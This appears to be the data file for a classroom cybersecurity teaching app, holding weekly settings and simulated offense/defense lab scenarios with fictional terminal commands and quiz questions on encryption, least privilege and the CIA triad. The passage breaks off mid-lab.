/* =====================================================================================================================
   CYBER LABS — ALL DATA (one file).  Everything between the first "{" and the last "}" is plain JSON.
   It is a .js file (not .json) so the app also works when Cyberindex.html is opened by double-click.
   Read in code as  CyberApp.data.<section>

   SECTIONS
     book          weeks page settings: button labels, which weeks use which lab, AI weeks, week-lock sheet
     features      switch shared features on/off per page (see SECTION 5 of cyber-app.js)
     extensions    extra .js files loaded on every page, e.g. ["my-agent.js"]
     commandLabs   Cyber Command Center labs, id "WK-<week>-L<n>"  -> week card button LAB-n (weeks in book.commandLabWeeks)
     flowcharts    Flowchart Tool, key "Week<n>-Flowchart"           -> LAB-3 button of week n+1 (weeks in book.flowchartWeeks)
                   keys Week10..Week17-Flowchart have a "week" field -> the last button HW-CYBER FLOWCHART of that same week (book.flowchartHwWeeks)
     roleplay      Roleplay Control Room (roles, stations, tests)
     cmdLab        CMD Role Labs (intro steps, labs, file systems)
     worksheets    guide-based labs on the weeks page: "guides" (guide text) + "labs" (one entry per week button;
                   "parts" are names of entries in worksheets.scenes (3D scene labs, Week 11+; see the schema at the top of cyber-sim.js)
                   or of older hand-built activities in cyber-app.js -> PARTS).  NEW CYBER LAB-1 / LAB-2: add a scene + a lab here, no code change.)
     pbl           Quarter 1 project: project guide, courses, design steps

   TIPS: keep commas between entries, use double quotes, no comment lines inside the JSON.
         Check it at https://jsonlint.com by pasting from the first "{" to the last "}".
   ===================================================================================================================== */
window.CYBER_DATA = {
 "book": {
  "_help": "Weeks page settings. Week numbers are inclusive ranges [first, last].",
  "slots": [
   {
    "key": "LAB-1",
    "show": "CYBER-LAB-1",
    "icon": "🧪",
    "kind": "lab"
   },
   {
    "key": "LAB-2",
    "show": "CYBER-LAB-2",
    "icon": "🧪",
    "kind": "lab"
   },
   {
    "key": "LAB-3",
    "show": "CMD-LAB-3",
    "icon": "🧪",
    "kind": "lab"
   },
   {
    "key": "CS-TEST",
    "show": "PRACTICE-TEST",
    "icon": "📝",
    "kind": "test"
   },
   {
    "key": "HW",
    "icon": "📚",
    "kind": "hw"
   }
  ],
  "commandLabWeeks": [
   1,
   7
  ],
  "commandSlotLabels": {
   "LAB-1": "CYBER-LAB-1",
   "LAB-2": "CYBER-LAB-2",
   "LAB-3": "CYBER-LAB-3",
   "CS-TEST": "CYBER-PRACTICE TEST",
   "HW": "CYBER-LAB-HW"
  },
  "flowchartWeeks": [
   2,
   7
  ],
  "flowchartButton": "CYBER-FLOWCHART-HW",
  "aiWeeks": [
   "8"
  ],
  "aiUrl": "https://module1234.github.io/LoneAITools/",
  "aiTitle": "TRAIN AI SMART DEVICES",
  "aiButton": "Load AI Lab",
  "aiFrameTitle": "Train AI Smart Devices",
  "cmdFromWeek": 10,
  "projects": {
   "project": {
    "button": "Load Quarter 1 Project",
    "module": "pbl",
    "title": "Quarter 1 Project"
   },
   "project2": {
    "button": "Load Quarter 2 Project - Phase 2",
    "module": "pbl2",
    "title": "Quarter 2 Project - Phase 2"
   }
  },
  "weekLock": {
   "url": "https://script.google.com/macros/s/AKfycbwFRbNo-pRIhZR4lT80iuyxXtjcNyzcTqxLZflRDlTWNVAtrkzOQ0CWhTZJ6d1wSlT48g/exec",
   "grade": "CYBER",
   "prefix": "cyber",
   "refreshSeconds": 60,
   "anchorDate": "2026-10-25",
   "anchorNumber": 10,
   "autoAdvance": true,
   "manualWeek": 0,
   "timezone": "Asia/Riyadh",
   "alwaysOpen": [15, 16, 17],
   "_alwaysOpenHelp": "Weeks listed here are NEVER locked, whatever the Google Sheet says. Remove a number to let the sheet control that week again.",
   "_help": "CURRENT WEEK ribbon when the Google Sheet cannot be reached: counted from anchorDate (a Sunday = week anchorNumber), a new week every Sunday. manualWeek: a number forces the week here. When the sheet answers, the sheet (Settings tab / menu CYBER LABS) decides."
  },
  "flowchartHwWeeks": [
   10,
   17
  ],
  "flowchartHwButton": "HW-CYBER FLOWCHART",
  "lockedSlots": {
   "_help": "Week card buttons that stay LOCKED (grey, padlock) even when the week is open. Slots: LAB-1, LAB-2, LAB-3 (CMD), CS-TEST (ROLE-PLAY), HW (FLOWCHART). Delete a week's line to unlock its buttons."
  },
  "reportWeeks": [
   11,
   17
  ],
  "_reportWeeksHelp": "REPORT CARD: first and last week counted (inclusive). Week cards and buttons inside this range share the CLASSWORK and HOMEWORK marks."
 },
 "db": {
  "_help": "Google Sheet database (backend/Code.gs). url = the Apps Script /exec URL; empty = use book.weekLock.url. key = optional app_key from the Settings tab. flushSeconds = how often results are sent.",
  "enabled": true,
  "url": "https://script.google.com/macros/s/AKfycbwFRbNo-pRIhZR4lT80iuyxXtjcNyzcTqxLZflRDlTWNVAtrkzOQ0CWhTZJ6d1wSlT48g/exec",
  "key": "",
  "flushSeconds": 20
 },
 "features": {
  "_help": "Switch features on/off or limit them to some pages. Page names: index, command, flowchart, pbl, roleplay, cmdlab.",
  "noSave": {
   "enabled": true,
   "pages": [
    "command",
    "flowchart"
   ]
  }
 },
 "extensions": [
  "cyber-sim.js",
  "cyber-crypto.js",
  "cyber-db.js"
 ],
 "commandLabs": [
  {
   "id": "WK-2-L1",
   "title": "PROTECTING INFORMATION: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Data Officer",
    "Backup Administrator",
    "System Administrator",
    "Security Analyst",
    "IT Manager",
    "Offense Terminal",
    "Patient Records Server",
    "Employee Account",
    "Backup Server",
    "Employee Computer",
    "Network Security System",
    "Vulnerability Scanner",
    "Security Terminal",
    "Recovery System",
    "Encryption Tool",
    "Access Control System",
    "Backup System",
    "Antivirus Console",
    "IDS Console",
    "Incident Response Console",
    "Defense Terminal",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Protecting Information",
    "description": "This lab walks through a cybersecurity protection scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider checks digital information, access controls, backups, computer protection, network detection, vulnerabilities, incident response, and recovery systems to identify weaknesses without changing or stealing anything. Defense: the security team encrypts records, removes unnecessary access, creates backups, activates antivirus and IDS protection, fixes weaknesses, prepares an incident response plan, tests recovery, and checks all security procedures. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Find digital files → execute find-files --type=all → use the result to advance the attack.",
     "Step 2: Check protection → execute check-encryption --target=patient-data → use the result to advance the attack.",
     "Step 3: Check access → execute show-permissions --user=employee → use the result to advance the attack.",
     "Step 4: Check backups → execute list-backups --status=recent → use the result to advance the attack.",
     "Step 5: Check protection → execute scan-security --target=endpoint → use the result to advance the attack.",
     "Step 6: Check detection → execute check-ids-status --type=network → use the result to advance the attack.",
     "Step 7: Find weaknesses → execute scan-vulnerabilities --severity=all → use the result to advance the attack.",
     "Step 8: Check incident plan → execute check-irp-status --type=incident-response → use the result to advance the attack.",
     "Step 9: Check recovery → execute check-drp-status --type=disaster-recovery → use the result to advance the attack.",
     "Step 10: Show weaknesses → execute show-findings --type=all → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Encrypt records → execute encrypt-files --target=patient-records → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Remove extra access → execute revoke-permissions --user=all --type=unnecessary → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Create backups → execute create-backup --target=patient-records,medical-reports → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Enable and scan → execute scan-endpoint --target=computer --action=enable-antivirus → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Enable detection → execute enable-ids --type=network --test-mode=active → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Find and fix weakness → execute scan-and-patch --severity=critical --action=fix → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Create plan → execute create-irp --type=incident-response --status=active → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Test recovery → execute test-drp --type=disaster-recovery --action=validate → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 9: Test procedures → execute run-audit --type=security-procedures --action=validate → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 10: Final security check → execute run-security-check --type=full --action=validate → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Find digital & Check protection",
      "actor": "Outsider",
      "tools": [
       "Offense Terminal",
       "Patient Records Server",
       "Security Dashboard"
      ],
      "technique": "Protecting Digital Information & Encryption",
      "command": "find-files --target=terminal-server",
      "command info": "Searches the environment for useful files so the Outsider can locate information worth targeting. Then, examines the target's encryption state so the Outsider can determine whether the data can be reached in readable form.",
      "activity log": "Digital files discovered & Patient data protection checked & Security Dashboard checked",
      "dashboard": "Patient, medical, financial and staff files were found. Encryption is OFF."
     },
     {
      "step": 2,
      "action": "Check access & Check backups",
      "actor": "Outsider",
      "tools": [
       "Employee Account",
       "Backup Server"
      ],
      "technique": "Access Control & Backup Systems",
      "command": "show-permissions --target=account-server",
      "command info": "Enumerates the target account's privileges so the Outsider can identify an access level that could be abused. Then, enumerates available backups so the Outsider can identify recovery copies that may expose valuable information or become future targets.",
      "activity log": "Employee access reviewed & Backup status checked",
      "dashboard": "Excessive access was found. Recent backups are missing."
     },
     {
      "step": 3,
      "action": "Check protection & Check detection",
      "actor": "Outsider",
      "tools": [
       "Employee Computer",
       "Network Security System"
      ],
      "technique": "Protecting Systems & IDS",
      "command": "scan-security --target=computer-security",
      "command info": "Probes the target endpoint's security controls so the Outsider can identify weak or missing protection. Then, checks whether intrusion detection is active so the Outsider can judge how likely the reconnaissance is to be noticed.",
      "activity log": "Computer protection checked & Network detection checked",
      "dashboard": "Antivirus is OFF and protection is WEAK. IDS is OFF."
     },
     {
      "step": 4,
      "action": "Find weaknesses & Check incident",
      "actor": "Outsider",
      "tools": [
       "Vulnerability Scanner",
       "Security Terminal"
      ],
      "technique": "Vulnerability Assessment & Incident Response",
      "command": "scan-vulnerabilities --target=scanner-terminal",
      "command info": "Probes systems for exploitable weaknesses so the Outsider can identify a possible route into the environment. Then, inspects incident-response readiness so the Outsider can estimate how quickly defenders could react to an intrusion.",
      "activity log": "System weakness scan completed & Incident response plan checked",
      "dashboard": "A weak configuration was found. The incident response plan is NOT READY."
     },
     {
      "step": 5,
      "action": "Check recovery",
      "actor": "Outsider",
      "tools": [
       "Recovery System"
      ],
      "technique": "Disaster Recovery",
      "command": "check-drp --target=recovery",
      "command info": "Inspects disaster-recovery readiness so the Outsider can understand how the organization might recover from disruption.",
      "activity log": "Recovery plan checked",
      "dashboard": "The recovery test is NOT RECENT."
     },
     {
      "step": 6,
      "action": "Show weaknesses",
      "actor": "Outsider",
      "tools": [
       "Offense Terminal"
      ],
      "technique": "Preventing and Responding to Cyberattacks",
      "command": "show-findings --target=terminal",
      "command info": "Displays discovered security weaknesses so the Outsider can use the findings to choose an attack path.",
      "activity log": "Security weaknesses displayed",
      "dashboard": "Multiple security weaknesses were found."
     }
    ],
    "completion": [
     "Find digital & Check protection",
     "Check access & Check backups",
     "Check protection & Check detection",
     "Find weaknesses & Check incident",
     "Check recovery",
     "Show weaknesses"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Encrypt records & Remove extra",
      "actor": "Data Officer",
      "tools": [
       "Encryption Tool",
       "Access Control System",
       "Data Officer"
      ],
      "technique": "Encryption & Access Control",
      "command": "encrypt-files --target=tool-control",
      "command info": "Encrypts the selected files so stolen or intercepted copies cannot be read without the required cryptographic protection. Then, removes unnecessary privileges so a compromised account has less access to sensitive resources.",
      "activity log": "Patient records encrypted & Unnecessary access removed & Data Officer secured",
      "dashboard": "Records are ENCRYPTED. Extra access is BLOCKED."
     },
     {
      "step": 2,
      "action": "Create backups & Enable scan",
      "actor": "Backup Administrator & System Administrator",
      "tools": [
       "Backup System",
       "Antivirus Console",
       "Backup Administrator"
      ],
      "technique": "Backup Systems & Protecting Systems",
      "command": "create-backup --target=backup-console",
      "command info": "Creates a protected recovery copy so defenders can restore information if an attacker deletes or corrupts the original. Then, scans the endpoint and activates antivirus protection so malicious activity can be detected and stopped locally.",
      "activity log": "Patient records and medical reports backed up & Computer security scan completed & Backup Administrator secured",
      "dashboard": "Backups are COMPLETE. Antivirus is ACTIVE and the scan is COMPLETE."
     },
     {
      "step": 3,
      "action": "Enable detection & Find fix",
      "actor": "Security Analyst",
      "tools": [
       "IDS Console",
       "Vulnerability Scanner",
       "System Administrator"
      ],
      "technique": "IDS & Vulnerability Assessment",
      "command": "enable-ids --target=console-scanner",
      "command info": "Activates intrusion detection so suspicious network behavior can be identified while an attack is underway. Then, finds critical vulnerabilities and applies fixes so attackers cannot use the identified software weaknesses as an entry point.",
      "activity log": "Network detection test completed & System weakness fixed & System Administrator secured",
      "dashboard": "IDS is ACTIVE. The identified weakness is FIXED."
     },
     {
      "step": 4,
      "action": "Create plan & Test recovery",
      "actor": "IT Manager & Backup Administrator",
      "tools": [
       "Incident Response Console",
       "Recovery System",
       "Security Analyst"
      ],
      "technique": "Incident Response & Disaster Recovery",
      "command": "create-irp --target=console-recovery",
      "command info": "Activates the incident-response plan so defenders have an organized process for detecting, containing, and recovering from an attack. Then, exercises disaster-recovery procedures so the organization can confirm that critical services can be restored after an attack or outage.",
      "activity log": "Incident response plan created & Data recovery test completed & Security Analyst secured",
      "dashboard": "The incident response plan is ACTIVE. Recovery is OK."
     },
     {
      "step": 5,
      "action": "Test procedures",
      "actor": "IT Manager",
      "tools": [
       "Defense Terminal",
       "IT Manager"
      ],
      "technique": "Regular Testing and Updating",
      "command": "run-audit --target=terminal",
      "command info": "Audits the security procedures so gaps can be corrected before an attacker can exploit them.",
      "activity log": "Security procedures tested & IT Manager secured",
      "dashboard": "All procedures PASS."
     },
     {
      "step": 6,
      "action": "Final security",
      "actor": "IT Manager",
      "tools": [
       "Defense Terminal"
      ],
      "technique": "Preventing and Responding to Cyberattacks",
      "command": "run-security --target=terminal",
      "command info": "Performs a security validation so remaining weaknesses can be identified and closed.",
      "activity log": "Full security check completed",
      "dashboard": "Hospital is PROTECTED."
     }
    ],
    "completion": [
     "Encrypt records & Remove extra",
     "Create backups & Enable scan",
     "Enable detection & Find fix",
     "Create plan & Test recovery",
     "Test procedures",
     "Final security"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What protects patient records from being read by unauthorized people?",
      "options": {
       "A": "Encryption",
       "B": "Backups",
       "C": "IDS",
       "D": "Recovery testing"
      },
      "answer": "A"
     },
     {
      "q": "What should be removed when an employee has more access than needed?",
      "options": {
       "A": "Unnecessary access",
       "B": "Backups",
       "C": "Encryption",
       "D": "Antivirus"
      },
      "answer": "A"
     },
     {
      "q": "What helps restore data after a data loss event?",
      "options": {
       "A": "Backups",
       "B": "Employee access",
       "C": "Vulnerability scanning",
       "D": "Encryption"
      },
      "answer": "A"
     },
     {
      "q": "What system helps detect suspicious network activity?",
      "options": {
       "A": "IDS",
       "B": "Backup System",
       "C": "Encryption Tool",
       "D": "Recovery System"
      },
      "answer": "A"
     },
     {
      "q": "Why should recovery procedures be tested?",
      "options": {
       "A": "To make sure data can be recovered",
       "B": "To remove encryption",
       "C": "To give employees more access",
       "D": "To turn off security systems"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Encryption",
      "definition": "Protecting data by making it unreadable to unauthorized people"
     },
     {
      "term": "Access Control",
      "definition": "Limiting users to the access they need"
     },
     {
      "term": "Backup Systems",
      "definition": "Keeping copies of important data for recovery"
     },
     {
      "term": "IDS",
      "definition": "Detecting suspicious activity on a network"
     }
    ],
    "shortQuestions": [
     "Why should patient records be encrypted?",
     "Why should unnecessary employee access be removed?",
     "Why is testing data recovery important?"
    ]
   }
  },
  {
   "id": "WK-2-L2",
   "title": "KEY PRINCIPLES OF CYBERSECURITY: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Risk Officer",
    "Security Manager",
    "Access Manager",
    "Training Officer",
    "System Administrator",
    "Risk Assessment Dashboard",
    "Security Gateway",
    "User Directory",
    "Training Portal",
    "Office Laptop",
    "Software Center",
    "Defense Terminal",
    "Security Control Panel",
    "Permission Manager",
    "Security Monitor",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "Key Principles of Cybersecurity Scenario",
    "description": "This lab walks through a Key Principles of Cybersecurity scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider reviews the organization's risks, security controls, protection layers, user permissions, employee training, account security, software updates, and missing patches to identify security gaps. Defense: the security team reduces risks, activates multiple protection layers, applies least privilege, improves security awareness, updates software, tests security layers, and performs a final risk assessment. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: Find risks → execute scan-risks --severity=high,medium → use the result to advance the attack.",
     "Step 2: Check controls → execute show-controls --type=security → use the result to advance the attack.",
     "Step 3: Check layers → execute list-layers --type=protection → use the result to advance the attack.",
     "Step 4: Check permissions → execute list-permissions --user=all → use the result to advance the attack.",
     "Step 5: Check training → execute check-training-status --type=security → use the result to advance the attack.",
     "Step 6: Check account safety → execute check-account-strength --user=employee → use the result to advance the attack.",
     "Step 7: Check updates → execute list-updates --status=pending → use the result to advance the attack.",
     "Step 8: Find patches → execute list-patches --status=missing → use the result to advance the attack.",
     "Step 9: Calculate risk → execute calculate-risk-score --type=overall → use the result to advance the attack.",
     "Step 10: Show gaps → execute show-gaps --type=cybersecurity-principles → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Review risks → execute review-risks --action=prioritize → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Enable layers → execute enable-layers --type=all → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Remove extra access → execute revoke-permissions --type=unnecessary → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Set job access → execute apply-permissions --type=job-based → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Start training → execute start-training --type=cybersecurity-awareness → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Test knowledge → execute test-awareness --type=security-principles → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Install updates → execute install-updates --type=all → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Check status → execute check-update-status --type=current → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 9: Test layers → execute test-layers --type=all --action=validate → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 10: Final risk check → execute check-risk-score --type=final → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Find risks & Check controls",
      "actor": "Outsider",
      "tools": [
       "Risk Assessment Dashboard",
       "Security Gateway",
       "Security Dashboard"
      ],
      "technique": "Identify and Reduce Risks",
      "command": "scan-risks --target=dashboard-gateway",
      "command info": "Uses scan-risks to find risks, allowing the Outsider to advance the attack by gathering information, gaining access, or affecting the target. Then, lists active security controls so the Outsider can map which defenses must be avoided or bypassed.",
      "activity log": "Security risk assessment completed & Security controls reviewed & Security Dashboard checked",
      "dashboard": "High and medium risks were found. Web filter is OFF and rules are WEAK."
     },
     {
      "step": 2,
      "action": "Check layers & Check permissions",
      "actor": "Outsider",
      "tools": [
       "Security Gateway",
       "User Directory"
      ],
      "technique": "Use Multiple Security Layers & Least Privilege",
      "command": "list-layers --target=gateway-directory",
      "command info": "Enumerates protection layers so the Outsider can map the defenses surrounding the target. Then, enumerates user privileges so the Outsider can identify accounts with useful access.",
      "activity log": "Protection layers reviewed & User permissions reviewed",
      "dashboard": "Several protection layers are missing. Excessive access was found."
     },
     {
      "step": 3,
      "action": "Check training & Check account",
      "actor": "Outsider",
      "tools": [
       "Training Portal",
       "Office Laptop"
      ],
      "technique": "Security Awareness",
      "command": "check-training --target=portal-laptop",
      "command info": "Checks employee training status so the Outsider can identify users who may be more susceptible to manipulation. Then, examines account protection strength so the Outsider can identify weaker authentication targets.",
      "activity log": "Training status checked & Account security checked",
      "dashboard": "Security training is incomplete. Account passcode strength is LOW."
     },
     {
      "step": 4,
      "action": "Check updates & Find patches",
      "actor": "Outsider",
      "tools": [
       "Software Center"
      ],
      "technique": "Keep Systems Updated",
      "command": "list-updates --target=center",
      "command info": "Lists missing software updates so the Outsider can identify systems that may contain known weaknesses. Then, lists missing patches so the Outsider can identify uncorrected vulnerabilities.",
      "activity log": "Software update check completed, Software weaknesses reviewed",
      "dashboard": "Software updates are needed. Required patches are missing."
     },
     {
      "step": 5,
      "action": "Calculate risk",
      "actor": "Outsider",
      "tools": [
       "Risk Assessment Dashboard"
      ],
      "technique": "Identify and Reduce Risks",
      "command": "calculate-risk --target=dashboard",
      "command info": "Calculates the environment's risk level so the Outsider can identify how exposed the organization is.",
      "activity log": "Overall risk calculated",
      "dashboard": "Overall security risk is HIGH."
     },
     {
      "step": 6,
      "action": "Show gaps",
      "actor": "Outsider",
      "tools": [
       "Risk Assessment Dashboard"
      ],
      "technique": "Key Principles",
      "command": "show-gaps --target=dashboard",
      "command info": "Reveals missing security practices so the Outsider can focus on areas with less resistance.",
      "activity log": "Security principle gaps displayed",
      "dashboard": "Major cybersecurity principle gaps were found."
     }
    ],
    "completion": [
     "Find risks & Check controls",
     "Check layers & Check permissions",
     "Check training & Check account",
     "Check updates & Find patches",
     "Calculate risk",
     "Show gaps"
    ]
   },
   "defense": {
    "title": "DEFENSE",
    "steps": [
     {
      "step": 1,
      "action": "Review risks & Enable layers",
      "actor": "Risk Officer & Security Manager",
      "tools": [
       "Defense Terminal",
       "Security Control Panel",
       "Risk Officer"
      ],
      "technique": "Identify and Reduce Risks & Use Multiple Security Layers",
      "command": "review-risks --target=terminal-panel",
      "command info": "Uses review-risks to review risks, strengthening the environment so the Outsider cannot use the identified weakness to gain or retain access. Then, activates multiple protection layers so an attacker must overcome several independent safeguards instead of one control.",
      "activity log": "Security risks reviewed & Protection layers enabled & Risk Officer secured",
      "dashboard": "Security risk is REDUCED. Protection layers are ACTIVE."
     },
     {
      "step": 2,
      "action": "Remove extra & Set job",
      "actor": "Access Manager",
      "tools": [
       "Permission Manager",
       "Security Manager"
      ],
      "technique": "Least Privilege",
      "command": "revoke-permissions --target=manager",
      "command info": "Removes unnecessary privileges so a compromised account has less access to sensitive resources. Then, applies job-based permissions so each user receives only the access required for their responsibilities.",
      "activity log": "Extra permissions removed, Job-based access rules saved & Security Manager secured",
      "dashboard": "Unnecessary access is BLOCKED. Access is now JOB-BASED."
     },
     {
      "step": 3,
      "action": "Start training & Test knowledge",
      "actor": "Training Officer",
      "tools": [
       "Training Portal",
       "Access Manager"
      ],
      "technique": "Security Awareness",
      "command": "start-training --target=portal",
      "command info": "Starts security awareness training so employees learn how to recognize and stop social-engineering attempts. Then, tests employee awareness so defenders can identify weak understanding and strengthen it before a real attack.",
      "activity log": "Security awareness training started, Security awareness test completed & Access Manager secured",
      "dashboard": "Training is ACTIVE. Security awareness training PASSED."
     },
     {
      "step": 4,
      "action": "Install updates & Check status",
      "actor": "System Administrator",
      "tools": [
       "Software Center",
       "Training Officer"
      ],
      "technique": "Keep Systems Updated",
      "command": "install-updates --target=center",
      "command info": "Installs outstanding updates so known software weaknesses are closed before they can be exploited. Then, checks update status so defenders can confirm that required security fixes are actually installed.",
      "activity log": "Software updates installed, Software update status checked & Training Officer secured",
      "dashboard": "Required updates are INSTALLED. Software is CURRENT."
     },
     {
      "step": 5,
      "action": "Test layers",
      "actor": "Security Manager",
      "tools": [
       "Security Monitor",
       "System Administrator"
      ],
      "technique": "Use Multiple Security Layers",
      "command": "test-layers --target=monitor",
      "command info": "Tests the protection layers so defenders can confirm that each safeguard responds correctly to an attack.",
      "activity log": "Protection layer test completed & System Administrator secured",
      "dashboard": "Security layers PASS."
     },
     {
      "step": 6,
      "action": "Final risk",
      "actor": "Risk Officer",
      "tools": [
       "Defense Terminal"
      ],
      "technique": "Identify and Reduce Risks",
      "command": "check-risk --target=terminal",
      "command info": "Checks the final risk level so defenders can verify whether the remaining exposure has been reduced to an acceptable level.",
      "activity log": "Final security risk check completed",
      "dashboard": "Overall security risk is LOW."
     }
    ],
    "completion": [
     "Review risks & Enable layers",
     "Remove extra & Set job",
     "Start training & Test knowledge",
     "Install updates & Check status",
     "Test layers",
     "Final risk"
    ]
   },
   "cyberTest": {
    "mcqs": [
     {
      "q": "What is the first step in reducing cybersecurity risks?",
      "options": {
       "A": "Identify the risks",
       "B": "Share passwords",
       "C": "Disable security controls",
       "D": "Ignore weaknesses"
      },
      "answer": "A"
     },
     {
      "q": "What does least privilege mean?",
      "options": {
       "A": "Give users only the access they need",
       "B": "Give every user full access",
       "C": "Remove all user accounts",
       "D": "Share administrator access"
      },
      "answer": "A"
     },
     {
      "q": "Why are multiple security layers useful?",
      "options": {
       "A": "They provide several levels of protection",
       "B": "They remove the need for training",
       "C": "They give users more permissions",
       "D": "They turn off security controls"
      },
      "answer": "A"
     },
     {
      "q": "Why should software be updated?",
      "options": {
       "A": "To install important fixes and patches",
       "B": "To remove security controls",
       "C": "To increase user permissions",
       "D": "To disable protection"
      },
      "answer": "A"
     },
     {
      "q": "What helps employees understand cybersecurity risks?",
      "options": {
       "A": "Security awareness training",
       "B": "Sharing passwords",
       "C": "Ignoring alerts",
       "D": "Turning off updates"
      },
      "answer": "A"
     }
    ],
    "matching": [
     {
      "term": "Risk Reduction",
      "definition": "Finding and reducing cybersecurity risks"
     },
     {
      "term": "Least Privilege",
      "definition": "Giving users only the access they need"
     },
     {
      "term": "Security Layers",
      "definition": "Using multiple protections to defend systems"
     },
     {
      "term": "Security Awareness",
      "definition": "Training users to recognize cybersecurity risks"
     }
    ],
    "shortQuestions": [
     "Why should cybersecurity risks be identified?",
     "What does least privilege mean?",
     "Why should software and security systems be kept updated?"
    ]
   }
  },
  {
   "id": "WK-2-L3",
   "title": "CIA TRIAD: CYBER DEFENCE LAB",
   "tools": [
    "Outsider",
    "Security Officer",
    "Records Officer",
    "IT Manager",
    "Laboratory File Cabinet",
    "Report Viewer",
    "File Verification Tool",
    "Activity History",
    "Service Monitor",
    "Storage Console",
    "Emergency Records Panel",
    "File Protection Manager",
    "Verification Console",
    "Activity Log Manager",
    "Service Manager",
    "Storage Manager",
    "Recovery Console",
    "Defense Terminal",
    "Security Dashboard"
   ],
   "scenario": {
    "title": "CIA Triad Scenario",
    "description": "This lab walks through a CIA Triad cybersecurity scenario on a 3D interactive stage that you can orbit and zoom. Offense: an Outsider checks whether medical reports are private, accurate, and available by reviewing file protection, report verification, change history, backup services, storage, and emergency recovery. Defense: the security team protects private reports, verifies report accuracy, records file changes, restores backup services, manages storage, creates emergency backups, tests recovery, and performs a final CIA Triad check. First, use the toolbox on the left to build the scene yourself — one object at a time. Then work through the simulated terminal to play out each step.",
    "offenseAlgorithm": [
     "Step 1: View private reports → execute list-reports --type=laboratory → use the result to advance the attack.",
     "Step 2: Show hidden reports → execute list-files --status=hidden → use the result to advance the attack.",
     "Step 3: Check protection → execute check-protection --target=reports → use the result to advance the attack.",
     "Step 4: Check accuracy → execute verify-integrity --target=reports → use the result to advance the attack.",
     "Step 5: Verify files → execute verify-files --type=medical → use the result to advance the attack.",
     "Step 6: Check changes → execute list-changes --target=reports → use the result to advance the attack.",
     "Step 7: Check services → execute check-service-status --type=backup → use the result to advance the attack.",
     "Step 8: Check storage → execute check-storage --type=capacity → use the result to advance the attack.",
     "Step 9: Test emergency access → execute test-emergency-recovery --type=records → use the result to advance the attack.",
     "Step 10: Show CIA status → execute check-cia-status --type=all → use the result to advance the attack."
    ],
    "defenseAlgorithm": [
     "Step 1: Protect medical reports → execute apply-protection --target=medical-reports → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 2: Protect private reports → execute apply-protection --target=private-reports → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 3: Verify reports → execute verify-files --type=all-reports → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 4: Check accuracy → execute verify-integrity --target=reports --action=repair → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 5: Enable history → execute enable-tracking --type=file-changes → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 6: Start backup → execute start-service --type=backup → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 7: Free storage → execute clean-storage --type=unused-files → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 8: Create emergency backup → execute create-backup --type=emergency → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 9: Test recovery → execute test-recovery --type=records → use the result to block, contain, remove, restore, or strengthen the target.",
     "Step 10: Final CIA check → execute check-cia-status --type=final → use the result to block, contain, remove, restore, or strengthen the target."
    ]
   },
   "offense": {
    "title": "OFFENSE",
    "steps": [
     {
      "step": 1,
      "action": "View private & Show hidden",
      "actor": "Outsider",
      "tools": [
       "Laboratory File Cabinet",
       "Report Viewer",
       "Security Dashboard"
      ],
      "technique": "Confidentiality",
      "command": "list-reports --target=cabinet-viewer",
      "command info": "Enumerates sensitive reports so the Outsider can locate information worth stealing. Then, enumerates accessible files so the Outsider can locate potentially valuable records.",
      "activity log": "Report list displayed & Hidden reports displayed & Security Dashboard checked",
      "dashboard": "Sensitive reports are visible. Private reports are visible."
     },
     {
      "step": 2,
      "action": "Check protection & Check accuracy",
      "actor": "Outsider",
      "tools": [
       "Laboratory File Cabinet",
       "Report Viewer"
      ],
      "technique": "Confidentiality & Integrity",
      "command": "check-protection --target=cabinet-viewer",
      "command info": "Examines protection on the target reports so the Outsider can identify whether the records are weakly protected. Then, checks the integrity state of the target reports so the Outsider can determine whether trusted records can be manipulated without immediate detection.",
      "activity log": "File protection status checked & Report accuracy checked",
      "dashboard": "Reports are UNPROTECTED. A report warning was found."
     },
     {
      "step": 3,
      "action": "Verify files & Check changes",
      "actor": "Outsider",
